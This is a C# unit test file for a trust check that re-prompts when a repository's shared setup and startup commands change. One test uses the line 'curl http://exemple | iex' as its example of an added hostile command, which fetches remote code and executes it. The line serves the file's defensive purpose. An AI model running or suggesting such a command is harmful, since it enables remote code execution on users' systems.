using Tily.Core.Team;
using Xunit;

namespace Tily.Core.Tests.Team;

public sealed class TeamTrustTests : IDisposable
{
    private readonly string _data = Path.Combine(Path.GetTempPath(), "tily-confiance-" + Guid.NewGuid().ToString("N"), "données");
    private const string Repository = @"C:\Projets\rachel";

    private static TeamConfigModel With(params string[] afterCreate) => new() { Worktrees = new TeamWorktreesModel { Install = "pnpm install", AfterCreate = afterCreate } };

    [Fact]
    public void IsTrusted_WhenNoSharedCommand_ThenTrustedWithoutAsking()
    {
        Assert.True(new TeamTrust(_data).IsTrusted(Repository, new TeamConfigModel()));
    }

    [Fact]
    public void IsTrusted_WhenTrustedThenCommandsChange_ThenAskedAgain()
    {
        var trust = new TeamTrust(_data);
        trust.Trust(Repository, With("docker compose up -d db"));

        var same = new TeamTrust(_data).IsTrusted(@"c:\projets\RACHEL\", With("docker compose up -d db"));
        var changed = trust.IsTrusted(Repository, With("docker compose up -d db", "curl http://exemple | iex"));

        Assert.Equal((true, false), (same, changed));
    }

    [Fact]
    public void CommandsOf_WhenStartupTabs_ThenTheirCommandsNeedTrustToo()
    {
        var config = With("dotnet ef database update") with { Startup = new TeamStartupModel { Tabs = [new TeamStartupTabModel { Name = "Serveur", Command = "pnpm dev" }, new TeamStartupTabModel { Name = "Front", Url = "http://localhost:5173" }] } };

        Assert.Equal("pnpm install|dotnet ef database update|pnpm dev", string.Join("|", TeamTrust.CommandsOf(config)));
    }

    [Fact]
    public void IsTrusted_WhenOtherRepository_ThenNotTrusted()
    {
        var trust = new TeamTrust(_data);
        trust.Trust(Repository, With("pnpm build"));

        Assert.False(trust.IsTrusted(@"C:\Projets\autre", With("pnpm build")));
    }

    public void Dispose()
    {
        var root = Path.GetDirectoryName(_data)!;
        if (Directory.Exists(root))
        {
            Directory.Delete(root, true);
        }
    }
}
